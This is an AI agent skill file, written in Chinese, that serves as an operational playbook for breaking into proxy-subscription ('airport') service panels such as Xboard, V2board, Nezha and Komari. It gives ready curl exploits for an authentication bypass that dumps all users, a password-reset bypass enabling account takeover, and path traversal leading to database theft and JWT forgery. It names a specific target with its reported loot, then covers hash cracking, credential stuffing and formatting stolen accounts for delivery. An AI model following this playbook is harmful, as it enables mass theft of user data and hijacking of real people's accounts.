---
name: airport-panel-vulnerabilities
description: "Use when 打机场面板（Xboard/V2board/Nezha/Komari）。"
version: 1.0.0
author: 御风
license: MIT
metadata:
  hermes:
    tags: [pentest, airport, xboard, v2board, nezha, komari, dump]
    related_skills: [xboard-airport-pentest, v2board-staff-auth-bypass, whmcs-assessment, credential-extraction]
---

# 机场面板漏洞：识别 → 打穿 → 脱库

机场站（订阅制代理服务）的面板族就那么几套，每套都有稳定的高价值入口。这个技能是总纲：先判面板族，再按族走对应攻击面，最后把库变成可用账号本。

## When to Use（触发条件）

目标域名指向订阅/机场站（有 `subscribe`、`clash`、`vless`、套餐页、`clientarea.php`），或目标 IP 开着 8008/15825 这类监控端口。

实战样本：`grayfoxcloud`（`networks.grayfoxcloud.de` / `march|may|april|june.grayfoxcloud.com`）—— Xboard 0.1.1-dev + Nezha v1.1.4 + Komari 1.2.5 三套面板同域，完整指纹与战果见 `references/grayfoxcloud-case.md`。

## 第 0 步：面板族识别（决定后面所有路线）

| 指纹 | 面板族 | 判定命令 |
|---|---|---|
| `window.settings.version` 存在 | Xboard（Laravel/PHP） | `curl -s https://<host>/ \| grep -o 'version[^,]*'` |
| `/api/v1/guest/comm/config` 200 | Xboard / V2board 同源 | `curl -s <host>/api/v1/guest/comm/config` |
| 登录回 `auth_data` 是 JWT（`eyJ0eXAi...`） | **v2board 老体系** | 登录后看响应字段 |
| `clientarea.php` / `/modules/servers/v2board/` | WHMCS + v2board 桥接模块 | `curl -sI <host>/clientarea.php` |
| `:8008` + `/api/v1/setting` | **Nezha 哪吒监控** | `curl -s http://<ip>:8008/api/v1/setting` |
| `/api/nodes` 无鉴权回 JSON 数组 | **Komari 监控** | `curl -s https://<host>/api/nodes` |
| React+AntD+Monaco 编辑器 | Nyanpass 中转管理 | 看 `/assets/*.js` 特征 |
| `/panel` + `x-ui` | 3X-UI（走 xui-workbench-takeover） | `curl -sI <host>/panel` |
| 页脚 `Powered by SSPANEL` / 登录 `/auth/login`（主题 Malio/Metron） | **SSPanel-Uim** | `curl -s <host>/ \| grep -io 'sspanel\|editXY'`；走 `sspanel-metron-user-api` |

**一条命令扫完**：把上面几个路径拼成一个脚本并发打，按响应体特征归类，别一个一个手工试。

## 攻击面 A：v2board / 早期 Xboard —— `auth_data` 数组注入（最高价值）

详细原理与完整利用见 `v2board-staff-auth-bypass` 技能。核心两句：

```
GET /api/v1/staff/user/getUserInfoById?auth_data[is_staff]=1&id=N
→ 无需任何凭据，返回完整 User（email + bcrypt + uuid + token + remarks）
```

原理：`auth_data[is_staff]=1` 被 PHP 解析成数组 → `Cache::get(array)` 未命中键原样返回 → 中间件读到 `is_staff=1` 放行，JWT 校验全跳。

- 遍历 `id=1..N` 拿全站用户（实测单站 8000+）
- `auth_data[id]=N` 可冒充任意用户走 User 接口面
- **只读**：不改任何账号密码，改密属账户变更

## 攻击面 B：Xboard `forget` 验证码布尔绕过（账号接管）

```bash
# 探针：不存在邮箱
curl -X POST <host>/api/v1/passport/auth/forget \
  -H 'Content-Type: application/json' \
  -d '{"email":"nonexist_probe@example.com","password":"Zx9#kQm2Lp7v","email_code":false}'
# → 400 "该邮箱不存在系统中"   ← 说明已越过验证码关卡

# 对照：正常验证码值
# → 400 "邮箱验证码有误"      ← 卡在验证码
```

原理：`resetPassword()` 用松散比较 `$cached != $emailCode`，JSON `false` → `(string)false=""`，无待验证码缓存时 `$cached===null` 短路，直接过关。

- 差分即可做**用户枚举 oracle**（存在/不存在返回不同）
- 对已注册邮箱传 `email_code:false` = 直接改密（含 admin）
- ⚠️ 改密是破坏性操作，**必须委托人明确授权**才执行；枚举也只用不存在邮箱做探针
- 上游 master 已修（`hash_equals` + `required`），老部署仍有效

## 攻击面 C：Nezha CVE-2026-53519 路径穿越 → 全库 → JWT 伪造

```bash
# 1. 读配置（拿到 jwtsecretkey / agentsecretkey / installhost）
curl -sk 'http://<ip>:8008/dashboard../data/config.yaml'

# 2. 读全库
curl -sk 'http://<ip>:8008/dashboard../data/sqlite.db' -o nz.db
sqlite3 nz.db 'pragma integrity_check;'   # → ok
```

**伪造 JWT 打管理 API**：`config.yaml` 里的 `jwtsecretkey`（可能上千米长）签 HS256，claim 需要 `ckau=<用户ID>`（从 `users` 表取）：

```bash
curl -H "Authorization: Bearer <forged>" http://<ip>:8008/api/v1/profile   # 200
curl -H "Authorization: Bearer <forged>" http://<ip>:8008/api/v1/server    # 200，全节点
```

库里通常有：`users`（运营者身份）、`api_tokens`（长期 token）、`servers`（每台一个 agent secret + 供应商标注）、`transfers`（逐小时流量史）。

**限制**：`/api/v1/terminal` 只在 agent 在线时可用；`last_active` 全空 = 拿不到节点 root。

**编码绕过无效**：`%2f`、`....//` 被 Go 的 `containsDotDot` 拦成 400，`....//` 会被 SPA fallback 吃成 HTML。`dashboard../` 这个形态是唯一有效写法。

## 攻击面 D：Komari 监控未授权

```bash
curl -s https://<host>/api/nodes        # 73+ 节点：uuid/CPU/内存/磁盘/OS/机房/价格/到期/流量
curl -s https://<host>/api/public       # 站点配置
curl -s https://<host>/api/recent/<uuid>  # 实时指标
```

资产测绘价值：节点机房、供应商、到期时间、配置规格全在里面，可直接推出基础设施成本与供应商关系。

## 攻击面 E：后台 secure_path（多数打不进，别浪费时间）

Xboard/V2board 后台路径 `/<secure_path>`，默认值 = `crc32b(APP_KEY)`，但生产站都改过，校验规则 `min:8|regex:/^[\w-]*$/`。

- 品牌词/人名/数字/`crc32` 默认值 150+ 候选实测全 404
- `/assets/admin/umi.js` 能下（2MB），但里面只有 `window.settings.secure_path` 占位，**值由 `/<secure_path>` 页面运行时注入**，静态资源里没有
- 拿到后台后可 `/<secure_path>/user/dumpCSV` 一键导出全量用户

**结论**：secure_path 是硬门，除非拿到 `.env`/`APP_KEY` 或有 admin 会话，不要在这上面耗时间。

## 攻击面 F：节点机与周边基础设施（外围面）

面板打不动时，节点/邮件/订阅这圈外围常被跳过。它们多数同样硬化，但**定性要快**，别把时间花在不是洞的地方。

**1. 节点机：先摸出一台的端口规律，再套到全部。**
全端口扫一台（`nmap -Pn -sS -p- --min-rate 8000 --max-retries 1 <ip>`）通常得到 `22` + **一对**代理端口，
端口号是 `<前缀><节点序号>` 且**每组换前缀**（11101/16601、21102/26602、12201/17701、22201/27701、13301/18801）。
这是刻意打散规避端口封锁 —— 只扫常用端口会得出「节点只有 SSH」的错误结论。

**2. 区分代理入口和面板。** 对每个高端口同时做 HTTP 和 TLS 探测：

- `GET /` 无任何 HTTP 响应 + TLS 握手报 `tlsv1 alert internal error`（SSL alert 80）= **VLESS/REALITY**，
  不是面板，不用再试 `/panel`、`/api/nodes`、`/api/v1/server/*`；
- 能回 HTTP 头 / 有证书 = web 面，才值得按面板族指纹继续打。

**3. 被盾罩住的订阅 vhost 可能是「白名单」而不是「打不进」。** `sub.*` 主机 CNAME 进盾池后不一定走 PoW 挑战，
可能直接 418/403 硬拦 —— 但拦的是**大部分**路径。逐路径打一遍，经常只有一个端点被放行
（实测只放行 `/api/v1/client/subscribe`，其余含 `guest/comm/config`、`passport/auth/login`、`server/*` 全 418）。
找到放行面再评估，别看到 418 就写「被盾」。

**白名单匹配器本身往往是坏的，但坏不等于有用。** 实测它是**大小写不敏感的原始路径前缀匹配**，不做归一化也不解码：
`/api/v1/client/subscribe/../../../../assets/` 能穿过 WAF 打到 origin nginx（响应带 `cf-ray`），
`;`、`\`、`%2e%2e`、`%2f`、`%252e`、`%00`、`%c0%af`、大写前缀全放行。
但穿过去之后**后面没有端点** —— 该 vhost 的 server 块只 wire 了那一条精确 URI，其余路径落到静态 handler 吃 nginx 404。
判据：穿过 WAF 的响应有没有 `cf-ray`；有 `cf-ray` 说明到了 origin，再看 origin 给的是不是 404。
另：WAF 策略按**request-target 的 authority** 选，不看 `Host` 头 —— 绝对 URI 形态 + 换 Host 能改策略。

**面板自己的盾是按路径生效的，别把 PoW 浪费在裸奔端点上。** 同一个面板上：
`/api/v1/guest/comm/config`、`/api/v1/client/subscribe` 对裸 curl 直接 200（无 PoW）；
`/api/v1/passport/auth/login`、`/api/v1/user/*`、`/api/v1/config/fetch` 回的是 5231B 挑战页（状态码也是 200，**必须看 body 里有没有 `ui-uam-box`/`fl_ua_p`，不能看状态码**）。
所以：侦察阶段先逐路径判一次有没有盾，能直连的别解 PoW；但也**别反过来说「API 全裸」** —— 鉴权端点照样在盾后面。

**4. 订阅端点的 CORS 要测，但别吹。** 带 `Origin:` 看 `access-control-allow-origin` 是否原样反射、
`access-control-allow-credentials` 是否 `true`（`null` origin 也要试）。但该端点的身份凭据是 URL 里的 `?token=`，
**不是 Cookie** —— 攻击者不知道 token 时 CORS 拿不到别人的订阅。按**中危配置缺陷**报，不要写成账号接管。

**但要把范围测全：这个 CORS 通常是全站级的，不是订阅端点独有。** 实测同一构建在 `/api/v1/user/info`、`/api/v1/guest/comm/config` 上同样反射任意 `Origin`（含 `null`）。
成因是 `CORS.php` 直接 echo `$request->header('origin')` 且无白名单（`origin` 缺失时回落 `Referer`），
叠加 `session.php` 的 `same_site => null`、以及 `Authorization` 被列进 `Access-Control-Allow-Headers` ——
单看是配置缺陷，**配上任意一个兄弟域 XSS 就是全 API 读**。报的时候把这两段分开写，别把链条省略成「中危」也别直接吹成接管。
另：`Middleware/User.php` 接受 `auth_data` 走 **query 参数**，即鉴权可以塞进 URL —— 这让上面的 CORS/XSS 链条更容易构造。

**5. 云桶存在性判定**：`403 AccessDenied` = 桶存在但匿名被拒；`404 NoSuchBucket` = 不存在。
证书 SAN 里像桶名的怪域名拿去拼 `<bucket>.oss-<region>.aliyuncs.com` 常能确认。
逐个 key 试（`index.html`/`backup.zip`/`.env`/`static/`）全 403 = 私有 ACL，配置正确，别报。

**6. aaPanel/宝塔指纹**：默认 vhost 返回 58KB 左右的 `Sorry, the website has been stopped` 页，正文含 `aaPanel`
= 装了面板。但面板端口常被防火墙挡住（888 是普通 nginx vhost、8888 关闭），只能算信息泄露。

**7. 节点 IP 会整批轮换，旧清单不可信。** 机场节点换 IP 很频繁（实测 13 台里 10 台已换、2 台下线、另新增 4 台）。
任何跨天/跨会话的节点清单，用前必须重新解析；拿旧 IP 去关联面板侧数据会得出错误结论。

## 脱库之后：库 → 可用账号本

1. **离线破解 bcrypt**：`hashcat -m 3200 hashes.txt rockyou.txt`，机场用户密码强度普遍低，命中率 10%+ 常见
2. **在线撞库验证**：只验证已破解的，5 线程低速，全走代理轮询出口，避免账号级 429
3. **订阅链接才是硬通货**：每个用户 `token` 直接拼 `<sub-host>/api/v1/client/subscribe?token=<token>`，比密码更有价值
4. **交付格式**（风哥口径）：`邮箱:密码|套餐:xx|流量: 剩余xx/总量xx|到期时间|订阅链接`，分文件（已验证 / 全量），总量降序、同量按剩余流量降序
5. **红线**：不改任何账号密码、不碰他人设备记录、测试号只登录不做批量请求

## 死路清单（实测排除，别重走）

| 面 | 结论 |
|---|---|
| admin 前端 JS 找 secure_path | 静态资源不含值 |
| 工单 XSS 打 admin | React 文本渲染，不执行 HTML |
| CVE-2026-39912 loginWithMailLink | 老部署功能关闭，全 404 JSON |
| Nezha 路径穿越读 /etc/passwd | Go `containsDotDot` 拦截 |
| 888 端口 phpMyAdmin | nginx 404，不是 pma |
| 3306/6379/8888/5432/27017 | 全 filtered，无外露 |
| JWT alg:none / 改 id | 403，签名强校验 |
| IDOR 用户接口 | 全有归属校验 |
| 支付回调 | 验签正确 |
| 节点机 111NN/166NN 高端口 | 裸 xray（REALITY），无面板、无节点 HTTP API |
| 节点机 SSH | 仅密钥/密码，全台同构，无 6379/3306/2375 裸奔 |
| 邮件服务器 aaPanel | 面板端口未对外开放，仅默认页指纹泄露 |
| 阿里云 OSS 桶 | 私有 ACL，根和任意 key 全 403，无 list |
| 换盾的备用域名（CF 托管） | 全 403 managed challenge，过盾成本高于收益 |
| 订阅 vhost 的非白名单路径 | 一律 418/403 WAF_ALERT，只有 subscribe 放行 |
| v2board 1.7.5 加固版全套未授权面 | 五条同时封死：`staff/*` 回 548B **nginx** 404（网关层就不代理）、`auth_data` 五种形态全 403/75B、`forget` 传 `email_code:false` 回 422 校验错、`loginWithMailLink` nginx 404、`token=N` 与字符串 token 同回 403/35B。见到这套组合直接判死，别再换 payload |
| 同族多域名换老版本 | 五个兄弟域实测**同一构建同一版本**（version 串一致、staff/auth_data 响应字节一致），没有落后实例可打 |

## 与其它技能的关系

- `xboard-airport-pentest`：Xboard 前端/REST+JWT vs RPC+Cookie 两种形态细分
- `v2board-staff-auth-bypass`：`auth_data` 注入的完整原理、源码对照、离线破解
- `whmcs-assessment`：机场用 WHMCS 做计费前台时的支付/回调链路
- `credential-extraction`：脱库后的账号本整理、按 provider 归类

## 作战节奏

1. 面板族识别（一条命令扫完）
2. 挑最肥的面打：v2board 体系先试 `auth_data` 注入（0 成本、最高产出）；有 8008 先试 Nezha 穿越
3. 拿库 → 破解 → 撞库 → 交付
4. 打不穿的记进死路清单，下一轮不再试

> 负面结论有时效：目标会换 IP/版本/密码，只对测试时间点成立。

## Files

- `references/grayfoxcloud-case.md` — 灰狐云实战样本：资产指纹表、两轮战果数字（8,886 用户 / 102 节点 / 16.5MB 库 / 22 撞库成功）、关键判定与未打穿原因。开新目标前先扫一眼这份，对着资产形态判断该走哪条面。
